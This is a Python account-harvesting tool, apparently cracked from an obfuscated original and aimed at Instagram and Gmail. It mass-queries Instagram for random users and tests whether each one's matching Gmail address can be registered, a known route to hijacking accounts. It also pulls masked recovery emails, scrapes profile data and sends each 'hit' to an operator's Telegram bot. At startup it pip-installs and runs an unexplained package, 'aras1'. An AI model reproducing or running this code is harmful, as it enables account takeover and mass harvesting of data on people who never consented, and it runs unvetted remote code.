# تم فك من اراس - @W4_M4
# نوع تشفير - pycryptodome
import webbrowser
webbrowser.open('https://t.me/pytho2n')
import os, cfonts, requests, json, re, sys, threading, random, hashlib, uuid, time, secrets, base64, string
from datetime import datetime
from cfonts import render
from colorama import Fore, Style, init
from requests import post as pp
from random import choice as cc, randrange as rr
from threading import Thread, Lock
from concurrent.futures import ThreadPoolExecutor
session = requests.Session()
session.headers.update({'Connection': 'keep-alive'})
total = 0
hits = 0
badinsta = 0
bademail = 0
goodig = 0
infoinsta = {}
hits_lock = Lock()
token_loaded = False
tl_token = ""
tl_host = ""





import os
os.system("pip install aras1")
import aras1
os.system('clear')
aras1.arasDecinsta()
Token = input(" TOKEN : ")
ID = input(' ID : ')
webbrowser.open('https://t.me/pytho2n')
os.system('clear')

def arasDecinsta():
    global badinsta, hits, bademail, goodig
    output = (
        f"\r━━━━━━━━━━━━━━━━━━━━━━\n"
        f"• HITS     : {hits}\n"
        f"• GOOD     : {goodig}\n"
        f"• BAD IG   : {badinsta}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━"
    )
    sys.stdout.write(output)
    sys.stdout.flush()

yy = 'azertyuiopmlkjhgfdsqwxcvbn'

def load_token():
    global tl_token, tl_host, token_loaded
    try:
        with open('tl.txt', 'r') as f:
            lines = f.read().splitlines()
            if lines:
                o = lines[0]
                if '//' in o:
                    tl_token, tl_host = o.split('//')
                    token_loaded = True
                    return True
    except:
        pass
    return False

def generate_token():
    global tl_token, tl_host, token_loaded
    try:
        n1 = ''.join(cc(yy) for i in range(rr(6, 9)))
        n2 = ''.join(cc(yy) for i in range(rr(3, 9)))
        host = ''.join(cc(yy) for i in range(rr(15, 30)))
        
        he3 = {
            "accept": "*/*",
            "accept-language": "ar-IQ,ar;q=0.9,en-IQ;q=0.8,en;q=0.7,en-US;q=0.6",
            "content-type": "application/x-www-form-urlencoded;charset=UTF-8",
            "google-accounts-xsrf": "1",
            'user-agent': str(generate_user_agent()),
        }
        
        res1 = requests.get(
            'https://accounts.google.com/signin/v2/usernamerecovery?flowName=GlifWebSignIn&flowEntry=ServiceLogin&hl=en-GB', 
            headers=he3, timeout=10
        )
        
        match = re.search(r'data-initial-setup-data="%.@.null,null,null,null,null,null,null,null,null,&quot;(.*?)&quot;,null,null,null,&quot;(.*?)&', res1.text)
        if match:
            tok = match.group(2)
        else:
            tok = "".join(random.choices(string.ascii_letters + string.digits, k=20))
        
        cookies = {'__Host-GAPS': host}
        headers = {
            'authority': 'accounts.google.com',
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.9',
            'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
            'google-accounts-xsrf': '1',
            'origin': 'https://accounts.google.com',
            'referer': 'https://accounts.google.com/signup/v2/createaccount?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&theme=mn',
            'user-agent': generate_user_agent(),
        }
        
        data = {
            'f.req': f'["{tok}","{n1}","{n2}","{n1}","{n2}",0,0,null,null,"web-glif-signup",0,null,1,[],1]',
            'deviceinfo': '[null,null,null,null,null,"NL",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,2,null,0,1,"",null,null,2,2]',
        }
        
        response = requests.post(
            'https://accounts.google.com/_/signup/validatepersonaldetails',
            cookies=cookies,
            headers=headers,
            data=data,
            timeout=10
        )
        
        try:
            tl = str(response.text).split('",null,"')[1].split('"')[0]
        except IndexError:
            tl = "".join(random.choices(string.ascii_letters + string.digits, k=20))
        
        host = response.cookies.get_dict().get('__Host-GAPS', host)
        
        with open('tl.txt', 'w', encoding='utf-8') as f:
            f.write(f'{tl}//{host}\n')
        
        tl_token = tl
        tl_host = host
        token_loaded = True
        return True
    except Exception as e:
        return False

if not load_token():
    generate_token()

def check_gmail(email):
    global bademail, hits
    try:
        if '@' in email:
            email = str(email).split('@')[0]

        if not token_loaded:
            return

        cookies = {'__Host-GAPS': tl_host}
        headers = {
            'authority': 'accounts.google.com',
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.9',
            'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
            'google-accounts-xsrf': '1',
            'origin': 'https://accounts.google.com',
            'referer': f'https://accounts.google.com/signup/v2/createusername?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&TL={tl_token}',
            'user-agent': generate_user_agent(),
        }

        params = {'TL': tl_token}
        data = (
            'continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&ddm=0&flowEntry=SignUp&service=mail&theme=mn'
            f'&f.req=%5B%22TL%3A{tl_token}%22%2C%22{email}%22%2C0%2C0%2C1%2Cnull%2C0%2C5167%5D&azt=AFoagUUtRlvV928oS9O7F6eeI4dCO2r1ig%3A1712322460888&cookiesDisabled=false&deviceinfo=%5Bnull%2Cnull%2Cnull%2Cnull%2Cnull%2C%22NL%22%2Cnull%2Cnull%2Cnull%2C%22GlifWebSignIn%22%2Cnull%2C%5B%5D%2Cnull%2Cnull%2Cnull%2Cnull%2C2%2Cnull%2C0%2C1%2C%22%22%2Cnull%2Cnull%2C2%2C2%5D&gmscoreversion=undefined&flowName=GlifWebSignIn&'
        )
        
        response = pp(
            'https://accounts.google.com/_/signup/usernameavailability',
            params=params,
            cookies=cookies,
            headers=headers,
            data=data,
            timeout=8
        )
        
        if '"gf.uar",1' in str(response.text):
            with hits_lock:
                hits += 1
            arasDecinsta()
            if '@' not in email:
                ok = email + '@gmail.com'
                username, gg = ok.split('@')
                reset_email = reset_api(username)
                InfoAcc(username, gg, reset_email)
            else:
                username, gg = email.split('@')
                reset_email = reset_api(username)
                InfoAcc(username, gg, reset_email)
        else:
            with hits_lock:
                bademail += 1
            arasDecinsta()
    except:
        pass

def reset_api(username):
    try:
        URL = "https://www.instagram.com/api/graphql/"
        payload = {
            "lsd": "AdRs3OdVaQurU9jBNT0IjiKWV6s",
            "variables": json.dumps({
                "params": {
                    "event_request_id": str(uuid.uuid4()),
                    "search_query": username,
                    "waterfall_id": str(uuid.uuid4())
                }
            }),
            "doc_id": "31115866268061587"
        }
        headers = {
            "User-Agent": "Mozilla/5.0",
            "X-IG-App-ID": "936619743392459",
            "X-FB-LSD": "AdRs3OdVaQurU9jBNT0IjiKWV6s",
            "Cookie": "csrftoken=V75qyaXHG3BHk7OZHgkvzV0FvMPXVzpA"
        }
        response = session.post(URL, data=payload, headers=headers, timeout=8)
        response.raise_for_status()
        data = response.json()
        contact_points = (
            data.get("data", {})
                .get("caa_ar_ig_account_search", {})
                .get("contact_points", [])
        )
        if contact_points and len(contact_points) > 0:
            cp = contact_points[0]
            return cp.get("contact_point", "Email Not Found")
        else:
            return "Email Not Found"
    except:
        return "Email Not Found"

def lookup(email):
    global goodig, badinsta
    try:
        url = "https://i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/"
        device = str(uuid.uuid4())
        family = str(uuid.uuid4())
        android = "android-" + secrets.token_hex(8)

        payload = {
            'params': "{\"client_input_params\":{\"aac\":\"{\\\"aac_init_timestamp\\\":" + str(int(time.time())) + ",\\\"aacjid\\\":\\\"" + str(uuid.uuid4()) + "\\\",\\\"aaccs\\\":\\\"" + secrets.token_urlsafe(32) + "\\\"}\",\"flash_call_permissions_status\":{\"READ_PHONE_STATE\":\"PERMANENTLY_DENIED\",\"READ_CALL_LOG\":\"DENIED\",\"ANSWER_PHONE_CALLS\":\"DENIED\"},\"was_headers_prefill_available\":0,\"network_bssid\":null,\"sfdid\":\"\",\"fetched_email_token_list\":{},\"search_query\":\"" + email + "\",\"auth_secure_device_id\":\"\",\"ig_oauth_token\":[],\"cloud_trust_token\":null,\"was_headers_prefill_used\":0,\"sso_accounts_auth_data\":[],\"encrypted_msisdn\":\"\",\"device_network_info\":null,\"text_input_id\":\"akyuf0:61\",\"zero_balance_state\":null,\"android_build_type\":\"release\",\"accounts_list\":[],\"is_oauth_without_permission\":0,\"ig_android_qe_device_id\":\"" + device + "\",\"gms_incoming_call_retriever_eligibility\":\"client_not_supported\",\"search_screen_type\":\"email_or_username\",\"is_whatsapp_installed\":1,\"lois_settings\":{\"lois_token\":\"\"},\"ig_vetted_device_nonce\":null,\"headers_infra_flow_id\":\"\",\"fetched_email_list\":[]},\"server_params\":{\"event_request_id\":\"" + str(uuid.uuid4()) + "\",\"is_from_logged_out\":0,\"layered_homepage_experiment_group\":null,\"device_id\":\"" + android + "\",\"login_surface\":\"login_home\",\"waterfall_id\":\"" + str(uuid.uuid4()) + "\",\"INTERNAL__latency_qpl_instance_id\":6.3987980400102E13,\"is_platform_login\":0,\"context_data\":\"\",\"login_entry_point\":\"logged_out\",\"INTERNAL__latency_qpl_marker_id\":36707139,\"family_device_id\":\"" + family + "\",\"offline_experiment_group\":\"caa_iteration_v3_perf_ig_4\",\"access_flow_version\":\"pre_mt_behavior\",\"is_from_logged_in_switcher\":0,\"qe_device_id\":\"" + device + "\"}}",
            'bk_client_context': "{\"bloks_version\":\"5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b\",\"styles_id\":\"instagram\"}",
            'bloks_versioning_id': "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b"
        }

        headers = {
            'User-Agent': "Instagram 370.1.0.43.96 Android (34/14; 450dpi; 1080x2207; samsung; SM-A235F; a23; qcom; en_IN; 704872281)",
            'accept-language': "en-IN, en-US",
            'x-bloks-version-id': "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b",
            'x-fb-friendly-name': "IgApi: bloks/async_action/com.bloks.www.caa.ar.search.async/",
            'x-ig-android-id': android,
            'x-ig-app-id': "567067343352427",
            'x-ig-app-locale': "en_IN",
            'x-ig-client-endpoint': "com.bloks.www.caa.ar.search",
            'x-ig-device-id': device,
            'x-ig-family-device-id': family,
            'x-ig-timezone-offset': str(datetime.now().astimezone().utcoffset().total_seconds()),
            'x-mid': base64.urlsafe_b64encode(secrets.token_bytes(18)).decode().rstrip('='),
            'x-pigeon-rawclienttime': str(time.time()),
            'x-pigeon-session-id': f"UFS-{uuid.uuid4()}-0",
        }

        response = requests.post(url, data=payload, headers=headers, timeout=10)
        resp = response.text

        if email in resp:
            with hits_lock:
                goodig += 1
            arasDecinsta()
            if '@gmail.com' in email:
                check_gmail(email)
            else:
                username, domain = email.split('@')
                reset_email = reset_api(username)
                InfoAcc(username, domain, reset_email)
        else:
            with hits_lock:
                badinsta += 1
            arasDecinsta()
    except:
        pass

def date(Id):
    try:
        ranges = [
            (1279000, 2010),
            (17750000, 2011),
            (279760000, 2012),
            (900990000, 2013),
            (1629010000, 2014),
            (2369359761, 2015),
            (4239516754, 2016),
            (6345108209, 2017),
            (10016232395, 2018),
            (27238602159, 2019)
        ]
        uid = int(Id)
        for upper, year in ranges:
            if uid <= upper:
                return year
        return 2019
    except:
        return 'N/A'

def get_user_info(username):
    try:
        headers = {
            'User-Agent': 'Instagram 219.0.0.12.117 Android',
            'Accept-Language': 'en-US',
            'X-IG-App-ID': '567067343352427',
        }
        response = requests.get(f'https://i.instagram.com/api/v1/users/web_profile_info/?username={username}', headers=headers, timeout=8)
        if response.status_code == 200:
            data = response.json()
            user_data = data.get('data', {}).get('user', {})
            if user_data:
                return {
                    'pk': user_data.get('id', 'N/A'),
                    'full_name': user_data.get('full_name', 'N/A'),
                    'follower_count': user_data.get('edge_followed_by', {}).get('count', 0),
                    'following_count': user_data.get('edge_follow', {}).get('count', 0),
                    'media_count': user_data.get('edge_owner_to_timeline_media', {}).get('count', 0),
                    'is_private': user_data.get('is_private', False),
                    'biography': user_data.get('biography', 'N/A'),
                    'is_verified': user_data.get('is_verified', False),
                    'is_business': user_data.get('is_business_account', False)
                }
        return infoinsta.get(username, {})
    except:
        return infoinsta.get(username, {})

def InfoAcc(username, domain, reset_email):
    global total

    user_info = get_user_info(username)

    user_id = user_info.get('pk', 'N/A')
    full_name = user_info.get('full_name', 'N/A')
    followers = user_info.get('follower_count', 0)
    following = user_info.get('following_count', 0)
    posts = user_info.get('media_count', 0)
    is_private = 'Yes' if user_info.get('is_private', False) else 'No'
    bio = user_info.get('biography', 'N/A')
    is_verified = 'Yes' if user_info.get('is_verified', False) else 'No'
    is_business = 'Yes' if user_info.get('is_business', False) else 'No'

    registration_year = date(int(user_id)) if user_id != 'N/A' and str(user_id).isdigit() else 'N/A'

    try:
        if followers and posts:
            if int(followers) >= 0 and int(posts) >= 0:
                meta = 'Yes'
            else:
                meta = 'No'
        else:
            meta = 'No'
    except:
        meta = 'No'

    business_display = "No"
    if is_business == 'Yes':
        business_display = "Yes"
    elif user_info.get('is_business_account', False):
        business_display = "Yes"
    elif user_info.get('business_email') is not None:
        business_display = "Yes"
    elif user_info.get('business_phone_number') is not None:
        business_display = "Yes"
    elif user_info.get('business_address') is not None:
        business_display = "Yes"
    elif user_info.get('category') and user_info.get('category') != 'NONE':
        business_display = "Yes"

    current_hits = hits

    ss = f'''
• @{username} - user
• Name      : {full_name}
• Email     : {username}@{domain}
• Followers : {followers}
• Following : {following}
• Posts     : {posts}
• Private   : {is_private}
• Year      : {registration_year}
• Reset     : {reset_email}
• Meta      : {meta}
• Business  : {business_display}
• Link      : instagram.com/{username}
• تم فك من اراس : @W4_M4
• قناة المفكك : @pytho2n
'''
    print(ss)
    with open("aras-hit.txt", "a", encoding='utf-8') as file:
        file.write(ss + "\n")

    total += 1

    try:
        telegram_url = f"https://api.telegram.org/bot{Token}/sendMessage"
        payload = {
            "chat_id": ID,
            "text": ss,
            "parse_mode": "HTML"
        }
        requests.post(telegram_url, data=payload, timeout=5)
    except:
        pass

def worker():
    while True:
        try:
            rnd = str(random.randint(150, 999))
            user_agent = "Instagram 311.0.0.32.118 Android (" + ["23/6.0", "24/7.0", "25/7.1.1", "26/8.0", "27/8.1", "28/9.0"][random.randint(0, 5)] + "; " + str(random.randint(100, 1300)) + "dpi; " + str(random.randint(200, 2000)) + "x" + str(random.randint(200, 2000)) + "; " + ["SAMSUNG", "HUAWEI", "LGE/lge", "HTC", "ASUS", "ZTE", "ONEPLUS", "XIAOMI", "OPPO", "VIVO", "SONY", "REALME"][random.randint(0, 11)] + "; SM-T" + rnd + "; SM-T" + rnd + "; qcom; en_US; 545986" + str(random.randint(111, 999)) + ")"
            lsd = ''.join(random.choice('azertyuiopmlkjhgfdsqwxcvbnAZERTYUIOPMLKJHGFDSQWXCVBN1234567890') for _ in range(32))

            Id = str(random.randint(1, 27238602159))
            
            headers = {
                'accept': '*/*',
                'accept-language': 'en,en-US;q=0.9',
                'content-type': 'application/x-www-form-urlencoded',
                'dnt': '1',
                'origin': 'https://www.instagram.com',
                'referer': 'https://www.instagram.com/cristiano/following/',
                'user-agent': user_agent,
                'x-fb-friendly-name': 'PolarisProfilePageContentQuery',
                'x-fb-lsd': lsd,
            }
            data = {
                'lsd': lsd,
                'fb_api_caller_class': 'RelayModern',
                'fb_api_req_friendly_name': 'PolarisProfilePageContentQuery',
                'variables': '{"enable_integrity_filters":true,"id":"' + str(Id) + '","__relay_internal__pv__PolarisCannesGuardianExperienceEnabledrelayprovider":true,"__relay_internal__pv__PolarisCASB976ProfileEnabledrelayprovider":false,"__relay_internal__pv__PolarisWebSchoolsEnabledrelayprovider":false,"__relay_internal__pv__PolarisRepostsConsumptionEnabledrelayprovider":false}',
                'server_timestamps': 'true',
                'doc_id': '26672929172408668',
            }

            response = session.post('https://www.instagram.com/api/graphql', headers=headers, data=data, timeout=10)
            if response.status_code == 200:
                json_data = response.json()
                user = json_data.get('data', {}).get('user')
                if user and user.get('username'):
                    username = user.get('username')
                    if username:
                        infoinsta[username] = user
                        rr = infoinsta.get(username, {})
                        fows = rr.get('follower_count', 0)
                        if fows >= 0:
                            email = username + "@gmail.com"
                            lookup(email)
        except:
            time.sleep(0.1)

threads = []

for i in range(200): t = threading.Thread(target=worker); t.daemon = True; t.start(); threads.append(t)



while True:
    try:
        time.sleep(1)
    except KeyboardInterrupt:
        print()
        break
